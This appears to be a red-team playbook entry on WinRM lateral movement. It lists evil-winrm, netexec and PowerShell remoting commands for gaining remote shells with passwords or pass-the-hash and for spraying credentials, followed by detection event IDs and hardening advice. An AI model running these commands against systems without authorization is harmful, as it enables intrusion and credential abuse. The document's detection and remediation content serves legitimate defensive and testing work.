---
id: LM-WINRM
title: "WinRM / Evil-WinRM Remote Management"
category: lateral-movement
attack: ["T1021.006"]
platforms: ["windows", "ad"]
tags: ["winrm", "wsman", "powershell", "evil-winrm", "5985"]
tools: ["evil-winrm", "netexec", "crackmapexec", "powershell"]
risk: medium
---
# WinRM / Evil-WinRM Remote Management

> **ATT&CK:** T1021.006 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Windows Remote Management (WinRM, the WS-Management/WSMan implementation) exposes PowerShell remoting over HTTP 5985 / HTTPS 5986 and is enabled by default on many servers. On an engagement you use Evil-WinRM or native Enter-PSSession/Invoke-Command to get an interactive PowerShell session on a target where your user is in the Remote Management Users or Administrators group. It is a favorite because it is a legitimate admin channel (so it blends in), supports Pass-the-Hash, and includes built-in file upload/download.

## Commands

```bash
# Interactive PowerShell shell over WinRM with upload/download and in-memory script loading.
evil-winrm -i <TARGET> -u <USER> -p '<PASSWORD>'
# Same via Pass-the-Hash using the NT hash.
evil-winrm -i <TARGET> -u <USER> -H <HASH>
# Spray/validate WinRM creds and run a command; '(Pwn3d!)' marks admin access.
netexec winrm <TARGET> -u <USER> -p '<PASSWORD>' -x "whoami /all"
# Native interactive remoting from a Windows foothold (no external tools).
Enter-PSSession -ComputerName <TARGET> -Credential <DOMAIN>\<USER>
# Run a scriptblock on one or many hosts in parallel — fan-out execution.
Invoke-Command -ComputerName <TARGET> -Credential $cred -ScriptBlock { whoami; hostname }
```

## Detection & OPSEC

Moderately detectable. On the target, WinRM activity logs to Microsoft-Windows-WinRM/Operational, and the session host process wsmprovhost.exe appears in 4688 process-creation events — wsmprovhost spawning cmd.exe/unusual children is a strong tell. Expect 4624 logon type 3 for the auth. Because WinRM runs PowerShell, Script Block Logging (Event 4104 in Microsoft-Windows-PowerShell/Operational) and Module Logging (4103) capture executed code if enabled, and Evil-WinRM's in-memory loaders surface there. Network-side, look for 5985/5986 connections from non-management hosts. Evil-WinRM blends with legitimate remoting, so command-content telemetry (4104) is often the best signal.

## Remediation

Restrict WinRM to designated management/jump hosts via host firewall and IPsec, and require HTTPS (5986) with valid certificates. Enable PowerShell Script Block Logging (4104) and transcription, and ship logs to a SIEM. Limit Remote Management Users / local Administrators membership and apply Just Enough Administration (JEA) to constrain what remote sessions can run. Add privileged accounts to Protected Users and enforce a tiered-admin model. Alert on wsmprovhost.exe spawning cmd.exe/powershell with suspicious arguments and on WinRM authentication from unexpected sources.

## References

- https://attack.mitre.org/techniques/T1021/006/
- https://github.com/Hackplayers/evil-winrm
- https://book.hacktricks.xyz/windows-hardening/lateral-movement/winrm

